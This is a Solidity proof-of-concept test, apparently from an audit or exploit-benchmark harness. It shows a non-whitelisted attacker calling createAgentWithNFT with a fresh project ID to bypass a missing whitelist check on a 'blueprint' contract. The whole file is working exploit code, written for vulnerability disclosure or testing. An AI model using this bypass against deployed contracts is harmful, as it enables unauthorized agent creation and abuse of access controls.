// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        uint256 tokenId = 1;
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker whitelisted");

        // Victim creates a project to test projectId reuse
        address victim = address(0xCAFE);
        bytes32 victimPid = keccak256("victimProject");
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(victimPid, "victimProposal", "https://victim.com");

        // Attacker tries to reuse victim's projectId -> should revert
        bytes memory reuseData = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            victimPid, "proposal", address(0), "https://example.com", tokenId
        );
        vm.prank(attacker);
        (bool reuseOk,) = address(blueprint).call(reuseData);
        assertFalse(reuseOk, "reuse should fail");

        // Attacker uses fresh projectId -> should succeed via missing whitelist check
        bytes32 freshPid = keccak256("freshProject");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            freshPid, "proposal", address(0), "https://example.com", tokenId
        );
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "nft not pickup");
    }
}
